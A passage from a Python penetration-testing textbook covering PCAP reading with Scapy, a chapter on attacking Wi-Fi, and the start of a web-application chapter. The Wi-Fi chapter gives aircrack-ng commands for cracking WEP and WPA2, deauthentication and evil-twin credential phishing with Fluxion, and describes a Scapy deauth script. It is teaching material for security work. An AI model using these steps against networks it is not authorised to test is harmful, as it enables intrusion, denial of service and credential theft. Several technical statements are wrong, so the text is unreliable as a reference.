In [Figure 6.27](#ch06.xhtml_fig6-27), when we execute our script, we extract only the source and destination IP from the PCAP file and ignore any other information:

![](images/Figure_6.27.png)

Figure 6.27: Scapy – read PCAP – custom information

Let us create a script that will catch only DNS requests inside the PCAP file for detecting any connection to malicious domains:

![](images/Figure_6.28.png)

Figure 6.28: Scapy – read PCAP – DNS

In [Figure 6.28](#ch06.xhtml_fig6-28) we created a new variable for the rdpcap method to read from the PCAP file. In lines 5 and 6, we used the for loop and if function to go through every packet. If DNSRR was found, it will print the domain name. As we see in [Figure 6.29](#ch06.xhtml_fig6-29), the script goes through every single packet and prints only the domain name of the DNS requests:

![](images/Figure_6.29.png)

Figure 6.29: Scapy – read PCAP – DNS results

[Conclusion](#contents.xhtml_sc2_191a)

In this chapter, we started by reading about network monitoring, why different entities need it, what are the techniques and tools of network monitoring, and how SNMP works inside the network. We also learned about the SOC, the socket library addresses family and their use.

In the practical part, we learned how to create a script that can sniff the different network-layers and how to read different layers’ headers to use them in our sniffer script. We gained the skill of how to monitor a network with the SCAPY library and how to use SCAPY to detect malicious connections. We also understood how to create a SCAPY script that can monitor the HTTP and DNS protocols and extract the packet payload from them.

At the end of the chapter, we learned how to use SCAPY to read the offline PCAP files and how to create custom functions to extract certain information from the packets.

In the next chapter, we will have a deeper understanding of the 802.11 packet header and how the different tools are being used nowadays in attacking wireless networks. We will gain the skills to create scripts to capture SSID using Python and get access to the access points clients. We will understand how the death authentication attack occurs, how to flood MAC addresses and finally, how to find and identify the hidden wireless networks.

[Further readings](#contents.xhtml_sc2_192a)

*   Scapy documentation: [https://docs.scrapy.org/en/latest/](https://docs.scrapy.org/en/latest/)
*   Socket INET address family: [https://docs.python.org/3/library/socket.html](https://docs.python.org/3/library/socket.html)

[General questions](#contents.xhtml_sc2_193a)

1.  Non-critical network assets are not considered an entry point to reach critical devices. True/false
2.  Security monitoring monitors all the incoming and outgoing data on the network, in which we track the malicious behavior or leaked data. True/false
3.  SNMP agent is a program that is packaged within the network element. This allows collecting all the management information databases. True/false
4.  Socket AF_PACKET is used for local communication. True/false
5.  SOCK_STREAM is used for the sequential packet socket. True/false
6.  SNMP Strings is a community string or security string which acts like a username and password that is used for authentication. True/false

[Programming questions](#contents.xhtml_sc2_194a)

1.  Struct module is used for handling the binary data which is stored in files or network connections. True/false
2.  (! 6s 6s H) is used for the ethernet format. True/false
3.  (! 8x B B 2x 4s 4s) is used for the TCP format. True/false
4.  packet.getlayer method tests the existence of the layer and returns the layer. True/false
5.  sniff() method provides sessions that dissect the flow of the packets seamlessly. True/false
6.  str(pkt) prints the packet information. True/false

[Programming challenge](#contents.xhtml_sc2_195a)

An attacker has sent a malicious payload inside an ICMP packet. The blue team captures the network packets. Create a script that can extract the ICMP packet from the offline PCAP file and extract the malicious payload.

[Answers](#contents.xhtml_sc3_196a)

General questions:

1.  False
2.  True
3.  True
4.  False
5.  False
6.  True

Programming questions:

1.  True
2.  True
3.  False
4.  True
5.  True
6.  True

# [CHAPTER 7Attacking Wireless with Python](#contents.xhtml_ch07a)

[Introduction](#contents.xhtml_sc2_197a)

In the previous two chapters, we have learned how to gain the knowledge and skills to conduct penetration testing using Python to networks and how to perform port scanning and identify network services. We also learned how to sniff and manipulate the network packets and how to monitor and identify malicious connections.

In this chapter, we will investigate wireless networks and their different encryption methods. We will also learn how to exploit wireless networks since WiFi has become one of the main targets for criminals to access organizations, assists, and highly required assessment by organizations and governments.

[Structure](#contents.xhtml_sc2_198a)

In this chapter, the following topics will be covered:

*   802.11 packet headers
*   Wireless frequency and channels
*   Wireless BSSID and SSID and ESSID
*   Wireless encryption family
*   Wired Equivalent Privacy
*   Wireless (SSID) using Scapy
*   Deauthentication using Python

[Objectives](#contents.xhtml_sc2_199a)

By the end of this chapter, you will be able to understand the 802.11 packet headers, how are the wireless connections happening in the background, the wireless frequency, and the channels moving to wireless BSSID and SSID, and ESSID and the purpose of each of them.

You will also understand the different types of wireless encryptions and their weaknesses from an offensive perspective. You will know how to crack the WEP encryption key and use the dictionary method to attack the WPA/WPA2 keys. The chapter teaches how to use the evil twin method to attack WPA/WPA2 and understand how KRACK occurs.

You will create a Python script that can scan close networks and grab information like SSID, BSSID, channel, and encryption. You will also learn how to create a script that can send death packets, which allows to disconnect clients from the access point and grant the 4-way handshake.

[802.11 packet headers](#contents.xhtml_sc2_200a)

The understanding of how to crack or attacking wireless networks requires understanding the working of wireless networks in the first place.

Wireless networks use radio waves, like radios, the communications across the wireless networks are like two-way radio communications. First, a PC or laptop wireless adapter translates the data into radio signals and receives it using the antenna. Second, the wireless router receives the signal and then decodes it. The information is sent to the internet using a physically wired ethernet connection, and the same process works in reverse.

[Wireless frequency and channels](#contents.xhtml_sc2_201a)

Wireless uses frequencies of 2.4 GHz or 5 GHz. This frequency is higher than the one used for mobiles or televisions. The higher frequency allows for holding more data. 802.11 networking standards come in several versions:

*   802.11n: It was the first version. It was the slowest one and not commonly used during those days.
*   802.11b: This version works in the 2.4 GHz frequency; it handles data up to 11 megabits per second and uses Complementary Code Keying (CCK).
*   802.11g: This version also works in 2.4GHz frequency but we can say faster than 802.11b as it can handle data up to 54 megabits per second. It is faster as it uses more efficient coding techniques (OFDM).
*   802.11a: This version works in 5GHz and can hold data up to 54 megabits per second. Also, it uses OFDM coding. It contains new standards like 802.11n and is faster than 802.11g.

From the OSI layer perspective, only two layers differ from the ethernet link layer, which uses 802.11n instead of ethernet, and the physical layer, which uses radios instead of wires. The other layers are the same, which have the IP address, TCP, and UDP.

WiFi networks operate on 2.4GHz (892.11b/g/n) or 5GHz (802.11a/n) frequency, as mentioned before. This frequency is divided into smaller bands known as channels. We can say channel (1) is the lowest frequency.t. Three of the eleven channels can operate at the same time without overlapping or interfering, they are channels 1, 6, and 11 and every channel of them is 20MHz. If your next-door neighbor is using channel 2 and you are using channel 1, it should use channel 11 or 6 to avoid overlapping. In 5GHz 802.11n, it offers up to 23 non-overlapping channels.

[Wireless BSSID and SSID and ESSID](#contents.xhtml_sc2_202a)

Basic Service Set Identifier (BSSID), Service Set Identifier (SSID), and Extended Service Set Identifier (ESSID) all have different meanings and describe different sections in a wireless network. SSID is simply the name of the network you are connected to as every wireless network needs a unique name and SSID that plays a big role in wireless phishing attacks which we will discuss later in this chapter. Almost all the devices nowadays can identify the available SSID networks within the range. Let us take a look at these:

*   Basic Service Set Identifiers: BSSID is the MAC address of the access point (AP) or the radio interface or network interface card that the users are currently connected to. Each access point has a range of MAC addresses assigned to them.

    Note: Identifying the BSSID is important to conduct wireless cracking attacks which we will learn later in this chapter.

*   Extended Service Set Identifier: ESSID is smaller than SSID, but ESSID is used across multiple access points. We can identify the information of the current wireless network we are connected to by typing this command in Linux (sudo iwlist scanning):

![](images/Figure_7.1.png)

Figure 7.1: Wireless network information

As we can see in [Figure 7.1](#ch07.xhtml_fig7-1), the MAC address of the access point is there which is the BSSID and the channel which is (6) and finally, the ESSID which is our wireless network name.

So, let us gather the information we have learned above in the following figure:

![](images/Figure_7.2.jpg)

Figure 7.2: 802.11 Association Process

Access point announces their availability to all clients by sending something called beacon frame, which holds the BSSID, SSID, and so on. Establishing a complete communication process between a client and access point requires the communication state to be authenticated and associated otherwise if the communication state is not authenticated or not associated the communication process will fail. To understand furthermore, let us see the following steps:

1.  The client will send probe requests to discover all the nearby 802.11 networks.
2.  The access point will receive the probe request, if the client has at least one common supported data rate, it will send back the probe response which is its SSID, encryption type, and so on.
3.  The client will choose the selected network and send an authentication request which will contain its identity and open the sequence to 0x0001.
4.  The access point will respond to its authentication and open the sequence to 0x0002.
5.  If the client failed to authenticate, the access point will respond with a death-authentication packet to change the state to the unauthenticated and unassociated state.
6.  If the client succeeds in authentication, the access point will send an authentication response. The client will send an association request to the access point, which is the supported data and SSID of AP.
7.  The access point will send an association response that contains the association ID, and then successful data transfer will begin.

[Wireless encryption family](#contents.xhtml_sc2_203a)

We learnt in brief about wireless encryption in [Chapter 1](#ch01.xhtml), but we will go deeper into the topic to understand encryption and its weak points.

[Wired Equivalent Privacy](#contents.xhtml_sc3_204a)

Wired Equivalent Privacy (WEP) was the most used security protocol in the world. It was the first security protocol being implemented. WEP can be hacked in a few seconds because the WEP key uses a clear-text message sent from the client, then it is encrypted and returned using a pre-shared key.

WEP has different key sizes. The common key lengths are 64 bits. However, it was increased to 128 or 256 bits, but 128 is still the most implemented and uses RC4 key scheduling. The WEP flaws not only in key management but also in the issue that the access point uses the same key for all clients.

In the first stage, the clients send the authentication request to the access point, and then the access point replies with a clear text challenge. The client sends the challenge text encrypted using the WEP key to the access point, at the final stage the access point decrypts the request and if it matches it sends a reply.

That means if an attacker can access the key, then they can compromise all clients. So, the attacker just needs to sniff the returned authentication frames to identify the key, which is only 104-bit.

The WEP algorithm has many issues. As we have known above, the WEP key is b4-bits entered in 10 hexadecimals. It gives 4 bits which in total is 40 bits and the remaining is the initialization vector (IV). It is used to initialize the keystream that is generated by RC4 and IV is only 24 bits. As we can see, the IV is too small and being sent in clear text, so it is easy to know the 104-bit key by capturing between 2000 and 4000 packets. Yes, WEP security issues have been fixed by WPA and WPA2 but many access points during those days still used WEP encryption and it is important to understand how it starts.

[Cracking WEP key](#contents.xhtml_sc4_205a)

Learning practically will let us understand how to crack the WEP. We will use the aircrack tool. The concept behind cracking the WEP is easy. It just needs to capture a significant number of IVs or capture enough data packets to recover the key.

The practical way will make us understand how to crack WEP and capture the packets to identify the key. We need three tools that exist in Kali Linux:

*   aircrack: This cracks the IVs.
*   airodump: It grabs the IVs.
*   aireplay: This is the packet injection to attack the access point.

First of all, you need to have an adapter that supports injection. You can know if your adapter supports the injection or not by typing (iwconfig). You will get the following output as shown in [Figure 7.3](#ch07.xhtml_fig7-3) and also show your network adapter that needs to be used:

![](images/Figure_7.3.png)

Figure 7.3: iwconfig – Identifies the adapter that supports injection

Make sure that you are close enough to the access point to be able to send and receive packets and do not forget that if you can receive packets that do not mean you can send packets to the access point.

The first step we need to apply is to put our network adapter in the monitor mode by typing the following command sudo airmon-ng start waln0 as we will see in the following [Figure 7.4](#ch07.xhtml_fig7-4):

![](images/Figure_7.4.png)

Figure 7.4: Put the network adapter in the monitor mode

As we can see in [Figure 7.4](#ch07.xhtml_fig7-4), we put our network adapter in the monitor mode (wlan0mon). To be able to crack the WEP network we need to know not only the SSID name but also the MAC address of the access point by typing the following command airodump-ng wlan0mon:

![](images/Figure_7.5.png)

Figure 7.5: airodump-ng scan for available networks

As we can see in [Figure 7.5](#ch07.xhtml_fig7-5), airodump scans the available access points and shows us SSID’s name along with the MAC address and encryption type, we are interested in SSID name (yehia) which shows the WEP encryption.

The next step is to start capturing the weak IVs that is going out of the access point to be able to crack the WEP by typing the following command airodump-ng –c 11 –w wep –bssid E0:B9:E5:B4:6D:17 wlan0mon as we can see in [Figure 7.6](#ch07.xhtml_fig7-6):

![](images/Figure_7.6.png)

Figure 7.6: ariodump-ng capturing weak IVs

Let us explain the preceding command:

*   -c 11: Indicates the access point channel which is number 11.
*   --bssid: Indicates the MAC address of the access point.
*   -w: Indicates the name of the file you want to save the captured IVs in.
*   -i: It is optional if you want to capture only the IVs and discard other data.

The next step is to use aireplay-ng to send fake authentication to the access point to make the access point accept our packet. For that, our MAC address needs to be associated with the access point otherwise, the access point will ignore our packet and send to us a deAuthentication packet. So, the new IVs will be created as the access point rejects our injected packets. To send the fake authentication packet, we type the following command aireplay-ng -1 0 –a E0:B9:E5:B4:6D:17 wlan0mon:

![](images/Figure_7.7.png)

Figure 7.7: ariodump-ng capturing weak IVs

As we can see in [Figure 7.7](#ch07.xhtml_fig7-7), we have sent our fake authentication packet and the access point replied that the authentication was successful. If you got a deAuthentication packet you just have to try again.

There are several techniques to use when it comes to packet injection like the ARP Request Replay, Replay Previous ARP, or the -p 0841 technique. In our case here, we will use the -p 0841 technique. This technique allows us to choose a specific packet to inject. That can occur in two ways. The first one is to capture a live packet or to capture from the PCAP file.

Access points will repeat the packets set for the broadcast MAC address. The MAC address that is FF:FF:FF:FF:FF FF, which is an ARP request, has that ability. Remember the packet must come from a WiFi client a to wired network, so, to apply that, we type the following command airplay-ng -2 -p 0841 -c FF:FF:FF:FF:FF:FF -b E0:B9:E5:B4:6D:17 wlan0mon. Let us explain the command:

*   -2: Means interactive replay.
*   -b: Means the MAC address of the access point.
*   -d: Means to choose the packets with a broadcast destination:

![](images/Figure_7.8.png)

Figure 7.8: airplay-ng packet injection

As we can see in [Figure 7.8](#ch07.xhtml_fig7-8), we have captured a packet, and it will ask us if we want to inject that packet. If we type yes, it will start the injection.

Note that it must read at least 5000 packets to be able to crack the key. The last step is to use aircrack to crack the WEP key by typing the command aircrack-ng web*.cap:

![](images/Figure_7.9.png)

Figure 7.9: aircrack-ng decrypting WEP Key

As we can see in [Figure 7.9](#ch07.xhtml_fig7-9), aircrack-ng has found the WEP encryption key.

[WiFi Protected Access](#contents.xhtml_sc3_206a)

WiFi Protected Access (WPA) improves the security issues WEP has. It still has poor security but is more secure than WEP and WPA. It comes with Temporal Key Integrity Protocol (TKIP) which is a more secure encryption than the WEP. Later, TKIP was replaced by Advanced Encryption Standard (AES). Most WPA configuration used during those days was pre-shared key (PSK) that uses 256-bit.

Also, WPA comes with message integrity checks to check if the attacker captures any packets between the access point and clients. WPA makes it more secure than WEP as it uses different encryption keys for every packet.

WPA keys can be managed in different ways:

*   WPA enterprise: This is an external authentication server and EAP.
*   WPA personal: This uses pre-shared keys without the need for any additional servers.

Both implantations generate the master key for the client and the access point. Also, WPA implements the 4-way handshake and group key handshake which generates a new key handshake. These generations occur to exchange data keys between the access point and client and verify both of them and know the master key.

[WiFi Protected Access II](#contents.xhtml_sc3_207a)

WiFi Protected Access II (WPA2) was released later in 2004, and it has enhanced security and made configuring the access points easier. WPA2 uses AES instead of TKIP and is similar to WAP2-CCMP. If the password is short, then it can be cracked by brute force attack since nothing prevents the attacker from capturing the network traffic. The recommended password is 8 characters, but if the password forms 14 characters, it will be enough to defeat most brute force attacks. WPA2 also has two versions the same as that the WAP office and enterprise use. We can see the main comparison between them in the following diagram:

![](images/Figure_7.10.png)

Figure 7.10: WAP2 Home vs Enterprise

As we can see in [Figure 7.10](#ch07.xhtml_fig7-10), the main difference between WPA2 home and enterprise is that enterprise applying AES for CCMP is essential. The enterprise version deals with 802.11i.

WPA2 Enterprise, associated with the 802.11i standard, employs the 802.1x authentication protocol. This protocol enables Wi-Fi devices to authenticate using credentials, such as a username and password, through the EAP-TTLS/PAP protocol, or by using a security certificate via the EAP-TLS protocol. How does the connection work? Let us have a look at the steps:

1.  The client associates with the AP.
2.  The client then authenticates with the AP.
3.  The AP forwards this authentication request to the RADIUS server using the Extensible Authentication Protocol (EAP).
4.  Upon successful authentication of the client, the RADIUS server sends a response back to the AP.
5.  Along with the response, the RADIUS server also sends a randomly generated AES 256-bit master key (Pairwise Master Key or PMK) to the AP. This PMK is used to encrypt data for the current session only.

Deploying WPA2 enterprise requires the organization to deploy the RADIUS server.

On its perimeter, it can be in the (cloud), so the access points need to be configured with the encryption and RADIUS server information from the client side, we need to configure the OS with encryption and IEEE 802.1x settings, and then you will be able to connect to the enterprise WI-FI.

WPA2 has another security issue which is the WI-FI Protected Setup (WPS) that allows the attacker to use tools to recover WPS PIN in 4-10 hours. Recently, WPA2 suffered from the KRACK attack.

KRACK attacks exploits WPA2 so the attacker can steal the data that is transmitted over the network like credit card numbers, login credentials, or any data being delivered over the web. The attacker can use the KRACK attack and conduct man-in-the-middle attacks to make the victim visit fake websites or injecting malicious code into a real website.

How does a KRACK attack work? WPA2 is established through a four-way handshake. When the user tries to reconnect to the network, the whole process of a four-way handshake is not being implemented, but instead, the third part of the four-way handshake needs to be retransmitted for faster connection. So, the access point sends the third part of a four-way handshake many times to ensure the connection succeeds. The exploit occurs in that step.

![](images/Figure_7.11.jpg)

Figure 7.11: KRACK attack

As we can see in [Figure 7.11](#ch07.xhtml_fig7-11), the attacker can clone the same WiFi network as the user was previously connected to. The clone network can give internet access to the user so they will not identify the difference. So, simply when the user tries to reconnect, the attacker will force the user to reconnect to his/her cloned network, positioning him/herself as a man-in-the-middle.

The attacker keeps resending the third part of the handshake to the user and each time the user accepts the request some data is decrypted. Also, the attacker can establish this series of communication to crack the encryption key. Once the attacker cracks the WPA2 key, they can use SSLSTIP to force the user to visit the HTTP website and steal sensitive information.

[Cracking WAP/WPA2 key](#contents.xhtml_sc3_208a)

As we have known before, WPA and WPA2 can be cracked using the brute force attack if the WI-FI uses weak or known passwords, we are going to use aircrack-ng to conduct a brute force attack.

![](images/Figure_7.12.png)

Figure 7.12: airmon-ng scan available networks

As we see in [Figure 7.12](#ch07.xhtml_fig7-12), we used airmon-ng to scan the available networks within 2.4GHz using the same command we used in WEP. We are interested in the 3102 network, which is WPA2 and uses PSK/CCMP:

![](images/Figure_7.13.png)

Figure 7.13: airmon-ng DeAuth packets and capture handshake

In [Figure 7.1](#ch07.xhtml_fig7-1),3 we have sent the de-authentication packets to broadcast through this command (aireplay-ng -0 0 –a [AP MAC] wlan0mon) so we can capture the handshake. Note that sending a long attack will prevent the device from connecting. You can see also we have captured the handshake:

![](images/Figure_7.14.png)

Figure 7.14: aircrack-ng Crack WPA2

In [Figure 7.14](#ch07.xhtml_fig7-14) we used aircrack-ng to crack the WPA2 key using the dictionary attack through this command aircrack-ng /root/dictionary.txt wpa2.cap.

[WPA/WPA2 phishing attack](#contents.xhtml_sc3_209a)

The evil twin attack is different from a brute force attack as it is a social engineer attack. Simply, it creates a fake access point similar to the real one deceiving the user/clients to put the credential of the real access point into the fake one. We can call it a wireless phishing attack. One of the famous tools that can conduct this attack is Fluxion. [https://github.com/FluxionNetwork/fluxion](https://github.com/FluxionNetwork/fluxion). Fluxion is a security auditing and social-engineering research tool.

The fluxion tool is a social engineering tool that is made for wireless WPA/WPA2, so let us prepare our attack. When you open Fluxion, it will show two attack mechanisms - Captive Portal – Evil Twin and Handshake Snooper, as we can see in [Figure 7.15](#ch07.xhtml_fig7-15):

![](images/Figure_7.15.png)

Figure 7.15: Fluxion Attack Mechanisms

Once you select the target network, remember to use an interface that supports the monitor mode to capture network packets. First, we need to grab the handshake to ensure the clients submit the right password.

In this mechanism, we have two methods. The first method is passive. This method can be used when we target one client, and he/she is far away from the access point. It is completely silent and undetectable, but the disadvantage is that it takes a long time until the client connects again. This method disconnects the connected clients from the access point and during the process, it captures the 4-way handshake.

![](images/Figure_7.16.png)

Figure 7.16: Fluxion Capture 4-way Handshake

As we can see in [Figure 7.16](#ch07.xhtml_fig7-16), once fluxion captures the 4-way handshake, it will ask you to select another attack. In the aggressive mode, there is hash verification which determines if we captured enough frames to verify the password or not.

The verification occurs in two ways either simultaneously (asynchronously) or (synchronously). Asynchronously will run while capturing the data which could cause the system to slow down. Synchronously will halt the capturing before checking the handshake but it will stop listening while checking the handshake. Refer to the following figure:

![](images/Figure_7.17.png)

Figure 7.17: Fluxion Captive Portal

In the captive portal, you have the option to select to create the SSL certificate or disable the SSL certificate. In case you do not have a personal certificate, fluxion offers to create a generic one. Be aware that the generic certificate will not be trusted by any device and it will give warnings to the clients. Disabling the certificate will make the captive portal accept the un-encrypted connections. Once the attack is done many windows will open and the users will be forced to connect to the fake access point as we can see in [Figure 7.18](#ch07.xhtml_fig7-18):

![](images/Figure_7.18.png)

Figure 7.18: Fake access points by Fluxion

As we can see in [Figure 7.18](#ch07.xhtml_fig7-18), the fake access point portal has been created. Once the client is connected to it, it will open the captive portal and ask for the password. Once the client enters the password it will appear at Fluxion.

[WiFi Protected Access III](#contents.xhtml_sc3_210a)

As we saw earlier, WAP/WPA2 still suffer from critical issues. WiFi Protected 3) has been released for better security implementation like the adoption of Protected Management Frames (PMF) on all certified clients. PMF protects the multicast and unicast management action frames. This protection is against eavesdropping and fogging. Public Wi-Fis are protected against eavesdropping by using Opportunistic Wireless Encryption (OWE) which is a replacement for the old 802.11\. The data is encrypted even if you do not enter the password by using Individualized Data Protection (IDP) which allows every authorized session that has its encryption token.

WPA3 also ensures that vendors conduct regular checks on the certified clients and provide a higher cryptographic suite which is 128-bit. WPA3 disables the legacy protocols. WPA3 uses Simultaneous Authentication of Equals (SAE) handshake or the dragonfly handshake which protocols the WI-FI from the brute force attacks by allowing only one password guess per session. Even if the password was compromised it cannot be used again as WPA3 which has a new set of encryption keys that are generated every time the WAP3 connection is a success.

WPA3 has replaced WPS and uses WI-FI Device Provisioning Protocol (DPP) to add new devices using the QR code or password. Also, WPA3 comes with two versions of home and enterprise. For enterprise it uses 192-bit key sizes aligned with Commercial National Security Algorithm (CNSA) Suite, which is harder to attack.

![](images/Figure_7.19.png)

Figure 7.19: Different wireless version comparison

As we can see in [Figure 7.19](#ch07.xhtml_fig7-19), we have seen the security improvement being implemented from WEP to WPA3. Since we have a basic understanding of different wireless versions and their encryptions along with their security issues, we will see how to use Python to serve the wireless security assessment.

[Wireless SSID using Scapy](#contents.xhtml_sc2_211a)

Since we know how the wireless network works in the background and the 802.11 packet header, we will move to the practical part. We will learn how to create a Python script to scan the wireless SSID using the scapy module, but first, let us know how Scapy deals with the WLAN frames.

![](images/Figure_7.20.png)

Figure 7.20: Scapy WLAN frames

As we can see in [Figure 7.20](#ch07.xhtml_fig7-20), we open Scapy CLI and we can see the protocol options and layer by typing ls (DOT11), which is an 802.11 layer. We see the AP and clients’ MAC addresses. The following table shows Scapy 802.11 layers:

| Dot11 | 802.11 | Dot11Elt | 802.11 information element |
| Dot11ATIM | 802.11 ATIM | Dot11ProbeReq | 802.11 Probe Request |
| Dot11AssoReq | 802.11 Association Request | Dot11ProbeResp | 802.11 Probe Response |
| Dot11AssoResp | 802.11 Association Response | Dot11QoS | 802.11 QoS |
| Dot11Auth | 802.11 Authentication | Dot11ReassoReq | 802.11 Reassociation Request |
| Dot11Beacon | 802.11 Beacon | Dot11ReassoResp | 802.11 Reassociation Response |
| Dot11Deauth | 802.11 Deauthentication | Dot11WEP | 802.11 WEP packet |
| Dot11Disas | 802.11 Disassociation | RadioTap | RadioTap dummy |

Table 7.1: Scapy 802.11 layers

In [Figure 7.20](#ch07.xhtml_fig7-20), we have done a test which sends the Dot11 frame from the access point to the clients by typing the following: packet = Dot11(addr1="7c:8b:ca:67:e0:6f", addr2="00:c0:ca:76:30:b7", add3="00:c0:ca:76:30:b7" type=2,subtype=4). This command mentions addr1 which is the destination MAC and addr2 is the source and addr3 is BSSID MAC address, Type 2 and subtype=4 indicate the null frame. If we open Wireshark for packet, it will show the packet as the following [Figure 7.21](#ch07.xhtml_fig7-21):

![](images/Figure_7.21.png)

Figure 7.21: Scapy WLAN frames

Now let us create a Python script that can scan wireless access points within the range using scapy. As we have read before in this chapter, access points will always send frames holding information like SSID, channel, and so on, to all close wireless devices. So, our script login is very simple and sends beacon frames.

![](images/Figure_7.22.png)

Figure 7.22: Scapy scan wireless networks

As we can see in [Figure 7.22](#ch07.xhtml_fig7-22), we have imported the following libraries: pandas a library for data manipulation and analysis, particularly for tabular data.

*   From scapy.all import *: Imports the Scapy library, which is used for packet crafting and manipulation. Scapy allows for the sending, sniffing, dissecting, and forging of packets.
*   From threading import Thread: Imports the Thread class from the threading module, enabling concurrent execution of tasks. import time, os: These modules provide functions for working with time (e.g., sleep) and the operating system (e.g., executing shell commands with os.system). import colorama and from colorama import Fore: Colorama is a library for producing colored terminal output on Windows, Linux, and Mac OS. Fore is used to set the foreground color.
*   From line 9 to 10 WIFIN DataFrame: A Pandas DataFrame created to store information about Wi-Fi networks, with columns for BSSID (the unique identifier for the wireless access point), SSID (the network name), Channel, and Encryption type. The DataFrame is indexed by BSSID for quick access.
*   From line 12 to line 24 we used function get_encryption(packet): This function inspects a Wi-Fi packet to determine its encryption type. It looks for specific elements within the packet that denote WPA2 or WPA encryption; if none are found, it defaults to “Open” (no encryption).
*   From line 26 to line 33 we used callback(packet): A callback function for the Scapy sniffing operation. It processes each packet caught by the sniffer, extracts information about Wi-Fi networks (BSSID, SSID, channel, encryption), and populates the WIFIN DataFrame with this data.

![](images/Figure_7.23.png)

Figure 7.23: Scapy scan wireless networks

In [Figure 7.23](#ch07.xhtml_fig7-23), from line 34 to line 38 we have used OSS(): A function designed to continuously clear the terminal screen and print the current contents of the WIFIN DataFrame, effectively updating the display with real-time data about nearby Wi-Fi networks. From line 40 to line 45 we have used change_hop(). This function changes the wireless interface’s channel in a loop through available Wi-Fi channels. This is necessary for capturing packets on different frequencies, as Wi-Fi operates on multiple channels. From line 47 till the end the script it prompts the user to enter the name of the wireless interface to be used for sniffing. It then starts two threads: OSP: A thread for the OSS() function, which continuously updates the terminal display with the latest Wi-Fi network data. channel_hopy: A thread for the change_hop() function, which cycles through Wi-Fi channels to capture packets across the spectrum. Finally, the script calls sniff() from Scapy with the callback function as the packet processing callback, and the specified interface. This starts the packet capture process.

![](images/Figure_7.24.png)

Figure 7.24: Scapy scan wireless networks

As we can see in [Figure 7.24](#ch07.xhtml_fig7-24), the script has identified the nearby wireless stations with information like SSID, channel, and encryption type.

[Deauthentication using Python](#contents.xhtml_sc2_212a)

Previously, we have learned to use the deauthentication method to the access point to disconnect the clients, but there is another method that uses deauthentication against one of the clients and we do that to force the client to reconnect to the access point and to capture the 4 way-handshake or to force him/her to connect to our fake access point (Evil Twin). So, we need to create a script using scapy to send death authentication packets.

![](images/Figure_7.25.png)

Figure 7.25: Scapy deauth packets

In [Figure 7.25](#ch07.xhtml_fig7-25), we have imported the scapy and colorama module. In line 5, we have created a function deauth. Scapy has a Dot11Deauth() packet class which is sent death packets. We choose value number 7 which is a frame received from a non-associated station.

Also in the function, we have set verbose to value 1 as we can see the results while sending the deauth packets. In line 6, we have set the AP requesting a de-authentication from the client. This is why we set the destination MAC to the client MAC address, and the source set to access point MAC address. Note, if we change the target MAC to FF:FF:FF:FF:FF:FF it will cause a complete denial of services, which means the clients cannot connect to the access point.

In line 5, we have set the inter to (0.1) which is sending the packets every 0.1 seconds that makes the client disconnect for 10 seconds. From line 10 till the end, the main function is that we take the client and MAC address from us and how many packets we want to send. We used the if function for the count variable, to give us the option. If you want, then it changes the value to (0) and it will continue sending forever:

![](images/Figure_7.26.png)

Figure 7.26: Scapy deauth packets

As we can see in [Figure 7.26](#ch07.xhtml_fig7-26), we have put the source and destination MAC and number of packets 100 and mentioned our interface which is in the monitor mode, and the client is successfully disconnected for 10 seconds.

[Conclusion](#contents.xhtml_sc2_213a)

In this chapter, we started by learning about the 802.11 packet headers, wireless frequency and channels. We then moved to wireless BSSID, SSID and ESSID. We have learned about wireless encryption, its key strengths and weaknesses. We have learned how to use the aircrack family to crack WEP and WPA/WPA2 and how to use Fluxion to conduct a phishing attack against WPA/WPA2.

Also, we have learned how to create a script that can scan the nearby wireless networks and grab the information we need about them like BSSID, SSID, channel, and encryption type. We also learned how to create a script that can send a Deauth packet to clients and capture the 4-way handshake.

In the next chapter, we learn how to use Python with the different HTTP methods like GET, POST, TRACE, and so on. You will gain the skills of how to use the requests and beautiful soup modules. You will learn how to extract information from web applications like cookies, links, documents, and much more.

[General questions](#contents.xhtml_sc2_214a)

1.  802.11b: This version works in the 2.4 GHz frequency and handles data up to 11 megabits per second. True/false
2.  BBSID is used across multiple access points. We can identify the information of the current wireless network. True/false
3.  The information like channels, BSSID and SSID, and so on is called Beacon Frame. True/false
4.  (aireplay-ng) is used to send fake authentication to the access point. True/false
5.  WPA2 uses Advanced Encryption Standard (AES) instead of TKIP. True/false
6.  WPA2 enterprise does not require the organization to deploy (RADIUS) server. True/false
7.  The Evil Twin attack is different from a brute force attack as it is a social engineer attack. True/false
8.  WPA3 uses Simultaneous Authentication of Equals (SAE) handshake or Dragonfly. True/false

[Programming questions](#contents.xhtml_sc2_215a)

1.  Dot11AssoReq is for 802.11 Probe Response. True/false
2.  True or false: You can see the protocol options and layers by typing ls (DOT11). True/false
3.  Scapy has Dot11Deauth() packet class which is sent death packets. True/false
4.  If we set the target MAC to FF:FF:FF:FF:FF:FF it will cause a complete denial of services the layer back. True/false

[Answers](#contents.xhtml_sc3_216a)

General questions:

1.  True
2.  False
3.  True
4.  True
5.  True
6.  False
7.  True
8.  True

Programming questions:

1.  False
2.  True
3.  True
4.  True

[Programming challenge](#contents.xhtml_sc2_217a)

A penetration tester conducts an internal wireless assessment at a large corporation, and she did not find any WEP networks. She tried to crack WPA2 using the dictionary method and was successful. She will create a fake access point using scapy to deceive the employees to connect at her fake access point. Create that script.

[Further readings](#contents.xhtml_sc2_218a)

*   Scapy Dot11Documentation: [https://scapy.readthedocs.io/en/latest/api/scapy.layers.dot11.html](https://scapy.readthedocs.io/en/latest/api/scapy.layers.dot11.html)
*   802.11 Association Status, 802.11 Deauth Reason codes: [https://community.cisco.com/t5/wireless-mobility-documents/802-11-association-status-802-11-deauth-reason-codes/ta-p/3148055](https://community.cisco.com/t5/wireless-mobility-documents/802-11-association-status-802-11-deauth-reason-codes/ta-p/3148055)

# [CHAPTER 8Analyzing Web Applications with Python](#contents.xhtml_ch08a)

[Introduction](#contents.xhtml_sc2_219a)

So far, we have learned how to use Python 3 in infrastructure penetration testing, including cracking, networks, wireless, and network monitoring. However, almost all organizations or government entities have external and internal web applications that serve different tasks like clients, internal network data, or web services that serve a mobile application. This makes the web application security assessment essential for organizations and attackers.

In this chapter, we will read about the different HTTP methods that are the main languages when we try to find web security vulnerabilities. We will also learn how to use Python 3 and its methods. Also, we will read about the different Python web application modules. Finally, we will learn how to extract information from web applications like cookies, links, and other files.

[Structure](#contents.xhtml_sc2_220a)

In this chapter, the following topics will be covered:

*   HTTP methods with Python
*   Python modules
*   Parsing URLs
*   Extracting cookies
*   Extracting images and documents
*   Images metadata
*   Hidden web directories
*   Scrapy module

[Objectives](#contents.xhtml_sc2_221a)

